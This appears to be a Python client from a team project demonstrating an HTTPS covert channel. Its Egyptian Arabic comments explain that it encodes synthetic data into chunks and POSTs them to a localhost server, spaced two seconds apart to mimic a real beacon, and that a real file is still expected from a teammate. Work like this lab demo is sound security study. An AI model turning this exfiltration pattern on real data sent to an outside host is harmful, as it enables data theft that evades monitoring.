import json
import time
import requests
import sys
sys.path.append('..')  # عشان نقدر نستورد الـ encoder من الفولدر الأساسي

from encoder import encode_https

SERVER_URL = "http://127.0.0.1:8443"

def main():
    # هنا بنحط بيانات وهمية (synthetic) كمثال، لحد ما ناخد الملف الحقيقي من ممبر 4
    fake_data = b"This is synthetic test data for the HTTPS covert channel demo."

    chunks = encode_https(fake_data)
    print(f"[*] هنبعت {len(chunks)} chunk")

    for i, chunk in enumerate(chunks):
        response = requests.post(SERVER_URL, json=chunk)
        print(f"[+] اتبعتت chunk {i+1}/{len(chunks)} - الرد: {response.json()}")
        time.sleep(2)  # فاصل زمني عشان الشكل يبقى طبيعي زي beacon حقيقي

    print("[*] خلصنا نبعت كل الـ chunks")

if __name__ == "__main__":
    main()
